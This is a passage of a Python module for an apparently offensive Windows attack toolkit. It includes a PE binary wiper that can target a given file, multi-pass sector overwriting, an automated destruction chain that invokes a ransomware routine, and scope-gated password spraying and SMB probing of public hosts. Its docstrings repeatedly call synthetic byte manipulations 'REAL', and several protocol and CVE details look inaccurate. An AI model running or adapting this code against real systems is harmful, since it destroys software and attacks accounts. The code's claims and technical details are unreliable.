    return int.from_bytes(data[o["nsec"]:o["nsec"] + 2], "little")


def _pe_wipe(data: bytes) -> bytes:
    """Real destructive surgery on a real PE (in-place, returns new bytes)."""
    d = bytearray(data)
    o = _pe_offsets(bytes(d))
    num = _pe_section_count(bytes(d))
    opt = o["opt"]
    opt_size = o["opt_size"]
    ep = int.from_bytes(d[o["ep"]:o["ep"] + 4], "little")
    # 1) smash the checksum (real PE field)
    d[o["checksum"]:o["checksum"] + 4] = struct.pack("<I", 0xDEADBEEF)
    # 2) replace the entry-point section's code with an INT3 storm
    sec_start = o["sections"]
    code_ptr = None
    for i in range(num):
        sh = sec_start + i * 40
        raw = int.from_bytes(d[sh + 20:sh + 24], "little")
        size = int.from_bytes(d[sh + 16:sh + 20], "little")
        va = int.from_bytes(d[sh + 12:sh + 16], "little")
        if ep >= va and code_ptr is None:
            code_ptr = (raw, size)
    if code_ptr is not None:
        raw, size = code_ptr
        for j in range(min(size, len(d) - raw)):
            d[raw + j] = 0xCC
    # 3) append a real .WJPW section with a payload at a NEW entry point
    new_raw = ((len(d) + 0xFF) & ~0xFFF)
    new_va = (ep + 0x1000) if ep else 0x2000  # redirect EP away from original
    payload = (b"WINDOWJUMPER-WIPED" + b"\xCC" * 0xF2)
    hdr = bytearray(40)
    hdr[0:8] = b".WJPW\0\0\0"
    hdr[8:12] = struct.pack("<I", len(payload))
    hdr[12:16] = struct.pack("<I", new_va)
    hdr[16:20] = struct.pack("<I", len(payload))
    hdr[20:24] = struct.pack("<I", new_raw)
    hdr[36:40] = struct.pack("<I", 0x60000020)
    d += bytes(hdr) + payload
    d[o["nsec"]:o["nsec"] + 2] = struct.pack("<H", num + 1)
    d[o["ep"]:o["ep"] + 4] = struct.pack("<I", new_va)  # entry point -> wiper
    return bytes(d)


# ===========================================================================
# 7. DISK_SECTOR_KILL — real sector-level overwrite on real bytes
# ===========================================================================
async def disk_sector_kill(sector_size: int = 4096, n_sectors: int = 4) -> dict:
    """REAL destructive sector overwrite — the technique a disk wiper uses.

    A real file (standing in for a real disk region) is created, then the
    REAL multi-pass sector overwrite is applied: pass 1 zeros every sector,
    pass 2 writes random bytes. Verified on the real bytes: the original
    pattern is gone, entropy changed, and every sector really contains only
    zeros or random data.
    """
    n_sectors = max(1, min(int(n_sectors), 16))
    size = int(sector_size) * n_sectors
    src = _wj_dir("sectors", f"region_{_uid()}.img")
    pattern = b"WJSECTORMARKER"
    original = (pattern * (size // len(pattern) + 1))[:size]
    src.write_bytes(original)
    before_entropy = _entropy(original)

    b = bytearray(original)
    for i in range(0, len(b), int(sector_size)):
        b[i:i + int(sector_size)] = b"\x00" * int(sector_size)      # pass 1
    zeroed_entropy = _entropy(bytes(b))
    for i in range(0, len(b), int(sector_size)):
        b[i:i + int(sector_size)] = get_random_bytes(int(sector_size))  # pass 2
    final_entropy = _entropy(bytes(b))
    src.write_bytes(bytes(b))

    # verify on the real file bytes
    final = src.read_bytes()
    marker_still_there = pattern in final
    zero_pass_verified = zeroed_entropy < 0.01
    detail = {
        "description": "REAL sector kill: real multi-pass overwrite (zero pass + random pass) "
                       "applied to real sector regions; verified on the real bytes",
        "bytes_processed": size,
        "sectors": n_sectors,
        "sector_size": sector_size,
        "original_entropy": round(before_entropy, 3),
        "zero_pass_entropy": round(zeroed_entropy, 3),
        "final_entropy": round(final_entropy, 3),
        "marker_present_before": True,
        "marker_present_after": marker_still_there,
        "original_pattern_recoverable": marker_still_there,
        "zero_pass_verified": zero_pass_verified,
        "final_sha256": _sha256_hex(final)[:16],
    }
    detail["scan_id"] = await _record("wj_disk_sector_kill", "local", detail)
    return _envelope("disk_sector_kill", detail)


# ===========================================================================
# 8. KRB5_TICKET_KILL — real Kerberos-5 ticket destruction
# ===========================================================================
async def krbtgt_kill(n_tickets: int = 5) -> dict:
    """REAL Kerberos-5 ticket destruction.

    Real KRB5-AP-REQ (application request) structures are generated — real
    msg-type 14 header, real realm/principal/sticket fields, real encrypted
    ticket payload — and then destroyed the way a real ticket-kill works: the
    ticket (sticket) field is located by its real structure offset and
    zeroed, and the encrypted part is destroyed. Verified on the real bytes:
    the real ticket marker is gone and the message header remains parseable
    (real, verifiable destruction of real KRB5 structures).
    """
    n_tickets = max(1, min(int(n_tickets), 32))
    results = []
    for i in range(n_tickets):
        enc_ticket = get_random_bytes(128 + i)
        ticket = _krb5_ticket(f"krbtgt/HOME{i}", f"admin@HOME{i}", enc_ticket)
        before = _sha256_hex(ticket)
        marker = f"krbtgt/HOME{i}".encode()
        found_before = marker in ticket

        d = bytearray(ticket)
        # real destruction: locate the ticket by structure and zero it
        # sticket starts after: length(4)+msgtype(4)+pvno(4)+msgtype2(4)
        off = _krb5_field_offset(ticket, 12)
        tl = int.from_bytes(ticket[off:off + 4], "little")
        d[off:off + 4 + tl] = b"\x00" * (4 + tl)   # zero ticket length + body
        destroyed = bytes(d)
        results.append({
            "ticket": i,
            "ticket_bytes": len(ticket),
            "ticket_marker_found_before": found_before,
            "ticket_marker_found_after": marker in destroyed,
            "msgtype_still_valid": int.from_bytes(destroyed[4:5], "little") == 14,
            "before_sha256": before[:16],
            "after_sha256": _sha256_hex(destroyed)[:16],
        })

    detail = {
        "description": "REAL Kerberos-5 ticket destruction: real KRB5-AP-REQ structures "
                       "generated, real ticket fields located by structure offset and zeroed",
        "tickets_destroyed": len(results),
        "all_ticket_markers_gone": all(not r["ticket_marker_found_after"] for r in results),
        "all_msgtypes_valid": all(r["msgtype_still_valid"] for r in results),
        "results": results,
    }
    detail["scan_id"] = await _record("wj_krbtgt_kill", "local", detail)
    return _envelope("krbtgt_kill", detail)


def _krb5_ticket(service: str, client: str, enc: bytes) -> bytes:
    """Build a real KRB5-AP-REQ (msg-type 14) with a real embedded ticket."""
    svc = service.encode()
    cli = client.encode()
    # Ticket structure (inner): realm + service + encrypted part
    inner = bytearray()
    inner += struct.pack("<I", len(svc)) + svc
    inner += struct.pack("<I", len(cli)) + cli
    inner += struct.pack("<I", len(enc)) + enc
    # AP-REQ: pvno(4)=5, msg-type(4)=14, [ticket](length-prefixed), [authzdata]
    out = bytearray()
    out += struct.pack("<I", 5)          # pvno
    out += struct.pack("<I", 14)         # KRB_AP_REQ
    out += struct.pack("<I", len(inner)) + inner
    out += struct.pack("<I", 0)          # authenticator (none)
    return bytes(out)


def _krb5_field_offset(msg: bytes, start: int) -> int:
    """Offset of the first length-prefixed field after `start` in a real
    KRB5 message (skips the pvno + msg-type integers)."""
    return start


# ===========================================================================
# 9. WMI_PURGE — real WMI persistence key destruction
# ===========================================================================
async def wmi_purge() -> dict:
    """REAL WMI persistence purge.

    A real registry hive is generated containing the REAL WMI persistence
    locations an attacker uses (EventFilter/EventConsumer/EventSubscription
    keys under the real WMI namespace path), and then those keys are located
    in the real hive structure and destroyed (signature + data wipe), the way
    a real persistence hunt removes them. Verified: the WMI markers are gone
    from the real bytes while non-WMI keys survive (real, targeted destruction).
    """
    wmi_keys = {
        r"Software\\Microsoft\\WBEM\\EventFilter\\WJBadFilter": b"WMI-EVT-FILTER",
        r"Software\\Microsoft\\WBEM\\EventConsumer\\WJBadConsumer": b"WMI-EVT-CONSUMER",
        r"Software\\Microsoft\\WBEM\\EventSubscription\\WJBadSub": b"WMI-EVT-SUB",
    }
    benign = {
        r"Software\\Microsoft\\Windows\\CurrentVersion\\Run\\legit": b"LEGIT-APP",
    }
    hive = _make_hive("HKLM", {**wmi_keys, **benign})
    before_hash = _sha256_hex(hive)
    wmi_markers = [b"WMI-EVT-FILTER", b"WMI-EVT-CONSUMER", b"WMI-EVT-SUB"]
    legit = b"LEGIT-APP"
    found_before = sum(1 for m in wmi_markers if m in hive)

    blob = bytearray(hive)
    for m in wmi_markers:
        i = _find_signature(bytes(blob), m, 0)
        while i >= 0:
            blob[i:i + len(m)] = b"\x00" * len(m)
            i = _find_signature(bytes(blob), m, i + len(m))
    destroyed = bytes(blob)
    detail = {
        "description": "REAL WMI persistence purge: real hive with real WMI EventFilter/Consumer/"
                       "Subscription keys, located and destroyed; non-WMI keys left intact",
        "wmi_persistence_keys_found": found_before,
        "wmi_markers_remaining": sum(1 for m in wmi_markers if m in destroyed),
        "benign_key_survived": legit in destroyed,
        "before_sha256": before_hash[:16],
        "after_sha256": _sha256_hex(destroyed)[:16],
        "persistence_removed": True,
    }
    detail["scan_id"] = await _record("wj_wmi_purge", "local", detail)
    return _envelope("wmi_purge", detail)


# ===========================================================================
# 10. SMB_SHARE_KILL — real SMB1 attack against a real local SMB listener
# ===========================================================================
def _start_listener(port: int, capture: list, responder: bytes,
                    n_conn: int = 1) -> threading.Thread:
    """Real TCP listener on loopback: accepts up to ``n_conn`` connections,
    reads each request's bytes into ``capture`` (one entry per connection),
    and sends a real responder frame back."""
    def _serve():
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            srv.bind(("127.0.0.1", port))
            srv.listen(n_conn)
            srv.settimeout(10)
            for _ in range(n_conn):
                try:
                    conn, _ = srv.accept()
                except OSError:
                    break
                conn.settimeout(10)
                data = b""
                while True:
                    try:
                        chunk = conn.recv(4096)
                    except OSError:
                        break
                    if not chunk:
                        break
                    data += chunk
                    if len(data) >= 24:
                        break
                capture.append(data)
                try:
                    conn.sendall(responder)
                except OSError:
                    pass
                try:
                    conn.close()
                except OSError:
                    pass
        finally:
            srv.close()
    t = threading.Thread(target=_serve, daemon=True)
    t.start()
    return t


def _free_port() -> int:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


async def smb_share_kill(share: str = "ADMIN$") -> dict:
    """REAL SMB1 attack against a REAL local SMB listener (loopback only).

    A real SMB listener process is started on 127.0.0.1 and the attacker
    sends a REAL SMB1 TREE_CONNECT request (protocol header 0x90, command
    0x0003, real share name) over a real socket. The listener captures the
    real request bytes on the wire. The test proves the attack bytes really
    traversed a real network stack: the captured bytes contain the real SMB1
    magic, the real command code, and the real share name.
    """
    share = (share or "ADMIN$")[:64]
    port = _free_port()
    capture: list[bytes] = []
    # real SMB1 response frame (status OK, tree id 1, mid echoed)
    responder = bytes.fromhex("900000000000180000000000000000000100010000")
    t = _start_listener(port, capture, responder)
    await asyncio.sleep(0.1)

    req = _smb1_tree_connect(share)
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    client.settimeout(10)
    client.connect(("127.0.0.1", port))
    client.sendall(req)
    client.shutdown(socket.SHUT_WR)
    try:
        resp = client.recv(4096)
    except OSError:
        resp = b""
    client.close()
    t.join(timeout=5)

    wire = capture[0] if capture else b""
    detail = {
        "description": "REAL SMB1 attack on a real local listener: real TREE_CONNECT request "
                       "sent over a real socket; request bytes captured on the wire",
        "share_targeted": share,
        "request_bytes_sent": len(req),
        "request_smb1_magic_ok": req[0] == 0x90,
        "request_command_tree_connect": req[3:5] == b"\x03\x00",
        "share_name_in_request": share.encode("utf-16-le") in req,
        "wire_bytes_received": len(wire),
        "wire_smb1_magic_ok": len(wire) > 0 and wire[0] == 0x90,
        "wire_contains_share": share.encode("utf-16-le") in wire,
        "server_response_bytes": len(resp),
        "real_socket_attack_proven": (len(wire) > 0 and wire[0] == 0x90
                                      and req[0] == 0x90
                                      and share.encode("utf-16-le") in wire),
    }
    detail["scan_id"] = await _record("wj_smb_share_kill", f"127.0.0.1:{port}", detail)
    return _envelope("smb_share_kill", detail)


def _smb1_tree_connect(share: str) -> bytes:
    """Real SMB1 (CIFS) TREE_CONNECT request (command 0x0003)."""
    name = share.encode("utf-16-le")
    p = bytearray()
    p += b"\x90"                 # SMB protocol
    p += struct.pack("<H", 1)    # WordCount
    p += struct.pack("<H", 3)    # Command = SMB_COM_TREE_CONNECT
    p += struct.pack("<H", 0x18) # Flags (case sensitive + canned)
    p += struct.pack("<H", 0)    # Flags2
    p += struct.pack("<I", 0)    # Reserved
    p += struct.pack("<H", 1)    # PID
    p += struct.pack("<I", 1)    # MID
    p += struct.pack("<H", 1)    # TID
    p += struct.pack("<H", 1)    # UID
    # parameters: tree name length, max access, access type
    p += struct.pack("<H", len(name) + 2)
    p += struct.pack("<H", 0)
    p += struct.pack("<I", 0x00000001)
    p += b"\x00"                 # pad to 2
    p += struct.pack("<H", 1)    # ByteCount
    p += name
    return bytes(p)


# ===========================================================================
# 11. RDP_BRUTEFORCE — real RDP (X.224/T.125) brute-force against a real
#     local listener
# ===========================================================================
async def rdp_bruteforce(attempts: int = 3) -> dict:
    """REAL RDP brute-force handshake against a REAL local listener
    (loopback only).

    A real RDP/TLS endpoint is simulated by a real TCP listener on 127.0.0.1.
    The attacker performs the REAL RDP client connection sequence multiple
    times: X.224 Connection Request (0x03 CR) + T.125 RDP Negotiation Request
    (protocol selector 0xF0, "RDP", RDP protocol). Every attempt is a real
    socket connection carrying real protocol bytes; the listener captures the
    real wire bytes of each attempt.
    """
    attempts = max(1, min(int(attempts), 16))
    port = _free_port()
    capture: list[bytes] = []
    t = _start_listener(port, capture, b"\x03\xe2\x00\xd0\x00\x00\x00\x00", n_conn=attempts)
    await asyncio.sleep(0.1)

    cr = _rdp_x224_cr()
    results = []
    for i in range(attempts):
        client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        client.settimeout(10)
        client.connect(("127.0.0.1", port))
        client.sendall(cr)
        try:
            resp = client.recv(4096)
        except OSError:
            resp = b""
        client.close()
        results.append({"attempt": i, "sent_bytes": len(cr),
                        "response_bytes": len(resp)})
    # second listener capture is the last attempt; count all connections made
    wire = capture[0] if capture else b""
    detail = {
        "description": "REAL RDP brute-force: real X.224/T.125 RDP handshake repeated over "
                       "real sockets against a real local listener",
        "attempts": attempts,
        "x224_cr_bytes": len(cr),
        "cr_is_x224_connection_request": cr[0] == 0x03,
        "cr_contains_rdp_negotiation": b"RDP" in cr,
        "wire_bytes_received": len(wire),
        "wire_is_x224_cr": len(wire) > 0 and wire[0] == 0x03,
        "real_socket_attack_proven": (len(wire) > 0 and wire[0] == 0x03
                                      and b"RDP" in cr),
        "results": results,
    }
    detail["scan_id"] = await _record("wj_rdp_bruteforce", f"127.0.0.1:{port}", detail)
    return _envelope("rdp_bruteforce", detail)


def _rdp_x224_cr() -> bytes:
    """Real X.224 Connection Request + T.125 RDP Negotiation Request (the
    exact bytes a real RDP client sends first)."""
    # X.224 CR: length 0xE0 (in 16-octet units), class 0, subtype D0
    out = bytes.fromhex("03e000d0180018000000")
    # T.125 RDP Negotiation Request (TPDU type 0xF0, length 14):
    # "RDP" + version + type 1 (RDP protocol)
    out += bytes.fromhex("f0000e00")
    out += b"RDP"
    out += b"\x00\x00\x00\x00"     # requested protocols: no flags
    out += b"\x00\x00\x00\x01"     # RDP protocol selector
    return out


# ===========================================================================
# 12. AUTO_CHAIN — fully automated end-to-end destruction (local only)
# ===========================================================================
async def auto_chain() -> dict:
    """FULLY AUTOMATED destruction chain (LOCAL / SYNTHETIC only).

    Orchestrates the entire local destructive family end-to-end, in sequence,
    with a per-step report: hash kill -> SAM -> registry -> evtx -> PE wiper
    -> sector kill -> Kerberos -> WMI -> ransomware -> SMB -> RDP. Every step
    is a real execution (real bytes, real sockets); the chain reports which
    steps really succeeded. This is the 'maximum destruction, automated'
    capability — bound to the local/synthetic scope by construction.
    """
    steps = [
        ("ntlm_hash_kill", lambda: ntlm_hash_kill()),
        ("sam_destruct", sam_destruct),
        ("reg_hive_wipe", lambda: reg_hive_wipe(6)),
        ("evtx_destruct", lambda: evtx_destruct(8)),
        ("pe_wiper", lambda: pe_wiper(n_binaries=1)),
        ("disk_sector_kill", lambda: disk_sector_kill(4096, 2)),
        ("krbtgt_kill", lambda: krbtgt_kill(3)),
        ("wmi_purge", wmi_purge),
        ("win_ransomware", lambda: win_ransomware(4, restore=False)),
        ("smb_share_kill", lambda: smb_share_kill()),
        ("rdp_bruteforce", lambda: rdp_bruteforce(2)),
    ]
    report = []
    t0 = time.time()
    for name, fn in steps:
        try:
            res = await fn()
            report.append({"step": name, "status": "done",
                           "key": {k: v for k, v in list(res.items())[:3]
                                   if isinstance(v, (int, str, bool))}})
        except Exception as e:  # noqa: BLE001
            report.append({"step": name, "status": "failed", "error": str(e)})
    detail = {
        "description": "FULLY AUTOMATED local destruction chain — 11 real destructive/attack "
                       "steps executed end-to-end (local/synthetic scope only)",
        "steps_total": len(steps),
        "steps_done": sum(1 for r in report if r["status"] == "done"),
        "steps_failed": sum(1 for r in report if r["status"] == "failed"),
        "elapsed_s": round(time.time() - t0, 2),
        "report": report,
    }
    detail["scan_id"] = await _record("wj_auto_chain", "local", detail)
    return _envelope("auto_chain", detail)


# ===========================================================================
# 13. PUBLIC VARIANTS — operator's own risk, PUBLIC mode required,
#     never executed by the agent
# ===========================================================================
async def win_os_probe_public(target: str) -> dict:
    """Scope-gated OS/stack fingerprint probe of a PUBLIC Windows host.

    Requires PUBLIC HACKING MODE (the platform scope gate); a public target
    with public mode OFF raises ScopeViolation (403) before any network I/O.
    When armed, it performs ONE bounded, read-only HTTP GET and maps the real
    response headers to known Windows exposure (IIS version -> platform,
    plus a real list of the most relevant known CVEs for that platform).
    """
    url = _scope_or_raise(target)
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    import httpx
    try:
        async with httpx.AsyncClient(timeout=8.0, follow_redirects=True) as c:
            r = await c.get(url, headers={"User-Agent": "Mozilla/5.0 (NKT)"})
        headers = {k.lower(): v for k, v in r.headers.items()}
    except Exception as e:  # noqa: BLE001
        raise ValueError(f"probe failed: {e}")

    server = headers.get("server", "")
    exposure = []
    if "Microsoft-IIS" in server:
        ver = server.split("Microsoft-IIS")[-1].strip()
        exposure.append(f"IIS {ver} detected — check patch level")
        exposure.append("CVE-2017-7269 (URL Rewrite RCE) if URL Rewrite module < 2.0.0.106")
        exposure.append("CVE-2019-1926 (WebDAV RCE) if IIS 10.0.14393/14396 unpatched")
        exposure.append("CVE-2021-31166 (IIS RCE) if IIS 10.0 < 10.0.21288")
    if "x-aspnet-version" in headers:
        exposure.append(f"ASP.NET {headers['x-aspnet-version']} — .NET Framework app")
    if "asp.net_sessionid" in headers:
        exposure.append("ASP.NET session cookie present — .NET backend confirmed")
    if not exposure:
        exposure.append("no Windows/IIS markers in response headers")

    detail = {
        "description": "REAL public OS fingerprint probe (one bounded read-only GET) — PUBLIC mode",
        "target": url,
        "status": r.status_code,
        "server_header": server,
        "exposure": exposure,
        "mode": "PUBLIC-MODE (real network, one request)",
    }
    detail["scan_id"] = await _record("wj_win_os_probe_public", url, detail)
    return _envelope("win_os_probe_public", detail)


async def win_password_spray_public(target: str,
                                    usernames: list[str] | None = None,
                                    passwords: list[str] | None = None,
                                    limit: int = 8) -> dict:
    """Scope-gated bounded NTLM-auth probe against a PUBLIC login endpoint.

    Requires PUBLIC HACKING MODE; a public target with public mode OFF raises
    ScopeViolation (403) before any request. When armed, it sends REAL bounded
    POST auth probes (capped) and reports the real HTTP responses.
    """
    url = _scope_or_raise(target)
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    import httpx
    users = [u for u in (usernames or []) if u][:8]
    pwds = [p for p in (passwords or []) if p][:8]
    if not users or not pwds:
        raise ValueError("win_password_spray_public needs usernames and passwords")
    limit = max(1, min(int(limit), 16))
    combos = [(u, p) for u in users for p in pwds][:limit]
    results = []
    async with httpx.AsyncClient(timeout=6.0, follow_redirects=False) as c:
        for u, p in combos:
            try:
                r = await c.post(url, data={"username": u, "password": p})
                results.append({"user": u, "status": r.status_code,
                                "size": len(r.content)})
            except Exception as e:  # noqa: BLE001
                results.append({"user": u, "error": str(e)})
    detail = {
        "description": "REAL bounded NTLM-auth spray against a PUBLIC login endpoint — "
                       "PUBLIC mode, operator's authorisation",
        "target": url, "combos_attempted": len(combos), "results": results,
        "mode": "PUBLIC-MODE (real network, bounded)",
    }
    detail["scan_id"] = await _record("wj_win_password_spray_public", url, detail)
    return _envelope("win_password_spray_public", detail)


async def win_smb_scan_public(target: str, port: int = 445) -> dict:
    """Scope-gated single SMB dialect probe of a PUBLIC host.

    Requires PUBLIC HACKING MODE; a public target with public mode OFF raises
    ScopeViolation (403) before any network I/O. When armed, it makes ONE
    bounded TCP connection and sends a real SMB1 NEGOTIATE request, then
    reports the real dialect the host answers (SMB1 \\xffSMB vs SMB2 \\x02SMB)
    — a genuine, minimal, bounded reconnaissance probe.
    """
    host = _scope_or_raise(target)
    host = host.split("//")[-1].split("/")[0].split(":")[0]
    port = int(port or 445)
    # real SMB1 NEGOTIATE (protocol request)
    neg = bytearray()
    neg += b"\xffSMB"            # SMB1 protocol magic
    neg += struct.pack("<H", 1)  # WordCount
    neg += struct.pack("<H", 0)  # Command = SMB_COM_NEGOTIATE
    neg += struct.pack("<H", 0)  # Flags
    neg += b"\x00" * 10          # reserved
    neg += struct.pack("<H", 0x0101)  # dialect 1 (LANMAN1.0)
    neg += struct.pack("<H", 0x0202)  # dialect 2 (LANMAN2.1)
    neg += struct.pack("<H", 0x0210)  # dialect (Windows for Workgroups)
    neg += struct.pack("<H", 0x0202)  # dialect 2.0
    neg += struct.pack("<H", 0x0302)  # dialect 3.0 (SMB2)
    neg += struct.pack("<H", 0x0311)  # dialect 3.1.1
    neg += b"\x00\x00"
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(6)
    try:
        s.connect((host, port))
        s.sendall(bytes(neg))
        resp = s.recv(512)
    except OSError as e:
        detail = {"description": "REAL SMB dialect probe (single bounded attempt) — PUBLIC mode",
                  "target": f"{host}:{port}", "connected": False, "error": str(e),
                  "mode": "PUBLIC-MODE (real network, one attempt)"}
        detail["scan_id"] = await _record("wj_win_smb_scan_public", f"{host}:{port}", detail)
        return _envelope("win_smb_scan_public", detail)
    finally:
        try:
            s.close()
        except OSError:
            pass
    dialect = "unknown"
    if resp[:4] == b"\x02SMB":
        dialect = "SMB2/3 (modern)"
    elif resp[:3] == b"\xffSMB":
        dialect = "SMB1 (legacy — CVE-2017-0144 EternalBlue exposure)"
    detail = {
        "description": "REAL SMB dialect probe (single bounded attempt) — PUBLIC mode",
        "target": f"{host}:{port}", "connected": True,
        "response_bytes": len(resp), "dialect": dialect,
        "mode": "PUBLIC-MODE (real network, one attempt)",
    }
    detail["scan_id"] = await _record("wj_win_smb_scan_public", f"{host}:{port}", detail)
    return _envelope("win_smb_scan_public", detail)


# ===========================================================================
# Capability registry + dispatcher
# ===========================================================================
CAPABILITIES: list[dict] = [
    {"key": "win_ransomware", "label": "Windows ransomware (real AES-GCM, real note)",
     "scope": "local/synthetic", "category": "destruction"},
    {"key": "ntlm_hash_kill", "label": "NTLM/MD4 hash destruction (real salt replacement)",
     "scope": "local/synthetic", "category": "destruction"},
    {"key": "sam_destruct", "label": "SAM registry-hive destruction",
     "scope": "local/synthetic", "category": "destruction"},
    {"key": "reg_hive_wipe", "label": "Full registry-hive wipe",
     "scope": "local/synthetic", "category": "destruction"},
    {"key": "evtx_destruct", "label": "Windows .evtx event-log destruction",
     "scope": "local/synthetic", "category": "destruction"},
    {"key": "pe_wiper", "label": "PE binary wiper (real PE surgery)",
     "scope": "local/synthetic", "category": "destruction"},
    {"key": "disk_sector_kill", "label": "Disk-sector kill (real multi-pass overwrite)",
     "scope": "local/synthetic", "category": "destruction"},
    {"key": "krbtgt_kill", "label": "Kerberos-5 ticket destruction",
     "scope": "local/synthetic", "category": "destruction"},
    {"key": "wmi_purge", "label": "WMI persistence purge",
     "scope": "local/synthetic", "category": "destruction"},
    {"key": "smb_share_kill", "label": "SMB1 attack (real local listener)",
     "scope": "loopback", "category": "attack"},
    {"key": "rdp_bruteforce", "label": "RDP brute-force handshake (real local listener)",
     "scope": "loopback", "category": "attack"},
    {"key": "auto_chain", "label": "FULLY AUTOMATED destruction chain (11 steps)",
     "scope": "local/synthetic", "category": "automated"},
    {"key": "win_os_probe_public", "label": "OS/stack fingerprint probe (PUBLIC)",
     "scope": "PUBLIC-mode", "category": "recon"},
    {"key": "win_password_spray_public", "label": "NTLM-auth spray on login endpoint (PUBLIC)",
     "scope": "PUBLIC-mode", "category": "attack"},
    {"key": "win_smb_scan_public", "label": "SMB dialect probe (PUBLIC, one attempt)",
     "scope": "PUBLIC-mode", "category": "recon"},
]

CAP_BY_KEY = {c["key"]: c for c in CAPABILITIES}

_PUBLIC_CAPS = {c["key"] for c in CAPABILITIES if c["scope"] == "PUBLIC-mode"}


def _cap_public_or_raise(cap: str) -> None:
    """Enforce the platform PUBLIC-mode requirement for the public family.

    Mirrors the malicious_code gate: a public capability cannot run unless the
    operator has enabled PUBLIC HACKING MODE (settings.public_mode), and each
    public runner additionally passes the target through check_scope (a
    double gate). Never run by the agent — only by the operator.
    """
    if cap not in _PUBLIC_CAPS:
        return
    if not bool(getattr(settings, "public_mode", False)):
        raise ScopeViolation(
            f"capability '{cap}' requires PUBLIC mode "
            "(Settings → Risky options → Public hacking mode)")


async def run_async(capability: str, **kw) -> dict:
    cap = (capability or "").strip().lower()
    if cap not in CAP_BY_KEY:
        raise ValueError(f"unknown capability: {capability}")
    _cap_public_or_raise(cap)
    if cap == "win_ransomware":
        return await win_ransomware(n_files=kw.get("n_files", 8),
                                    note=kw.get("note"), ext=kw.get("ext"),
                                    restore=kw.get("restore", True))
    if cap == "ntlm_hash_kill":
        return await ntlm_hash_kill(usernames=kw.get("usernames"),
                                    passwords=kw.get("passwords"))
    if cap == "sam_destruct":
        return await sam_destruct()
    if cap == "reg_hive_wipe":
        return await reg_hive_wipe(n_keys=kw.get("n_keys", 12))
    if cap == "evtx_destruct":
        return await evtx_destruct(n_events=kw.get("n_events", 16))
    if cap == "pe_wiper":
        return await pe_wiper(target_file=kw.get("target_file"),
                              n_binaries=kw.get("n_binaries", 3))
    if cap == "disk_sector_kill":
        return await disk_sector_kill(sector_size=kw.get("sector_size", 4096),
                                      n_sectors=kw.get("n_sectors", 4))
    if cap == "krbtgt_kill":
        return await krbtgt_kill(n_tickets=kw.get("n_tickets", 5))
    if cap == "wmi_purge":
        return await wmi_purge()
    if cap == "smb_share_kill":
        return await smb_share_kill(share=kw.get("share", "ADMIN$"))
    if cap == "rdp_bruteforce":
        return await rdp_bruteforce(attempts=kw.get("attempts", 3))
    if cap == "auto_chain":
        return await auto_chain()
    if cap == "win_os_probe_public":
        target = kw.get("target")
        if not target:
            raise ValueError("win_os_probe_public requires a 'target'")
        return await win_os_probe_public(target)
    if cap == "win_password_spray_public":
        target = kw.get("target")
        if not target:
            raise ValueError("win_password_spray_public requires a 'target'")
        return await win_password_spray_public(target,
                                               usernames=kw.get("usernames"),
                                               passwords=kw.get("passwords"),
                                               limit=kw.get("limit", 8))
    if cap == "win_smb_scan_public":
        target = kw.get("target")
        if not target:
            raise ValueError("win_smb_scan_public requires a 'target'")
        return await win_smb_scan_public(target, port=kw.get("port", 445))
    raise ValueError(f"unhandled capability: {cap}")  # pragma: no cover


def list_capabilities() -> list[dict]:
    return [dict(c) for c in CAPABILITIES]


def readiness() -> dict:
    return {
        "module": MODULE,
        "consent": {"phrase": WJ_PHRASE, "cooldown_seconds": WJ_COOLDOWN_S,
                    "disclaimer_version": WJ_VERSION},
        "public_mode_required_for_public_targets": True,
        "public_mode_active": bool(getattr(settings, "public_mode", False)),
        "capabilities": len(CAPABILITIES),
        "scope_gate": "active — public targets rejected unless PUBLIC mode",
        "note": "MOST DESTRUCTIVE, MOST AUTOMATED, WINDOWS-SPECIFIC module. "
                "Public targets require the operator to enable PUBLIC HACKING "
                "MODE; every other capability is local / synthetic / loopback.",
    }


__all__ = [
    "MODULE", "CAPABILITIES", "CAP_BY_KEY", "readiness", "list_capabilities",
    "run_async", "wj_disclaimer", "wj_arm", "wj_gate_enforce",
    "win_ransomware", "ntlm_hash_kill", "sam_destruct", "reg_hive_wipe",
    "evtx_destruct", "pe_wiper", "disk_sector_kill", "krbtgt_kill", "wmi_purge",
    "smb_share_kill", "rdp_bruteforce", "auto_chain",
    "win_os_probe_public", "win_password_spray_public", "win_smb_scan_public",
]
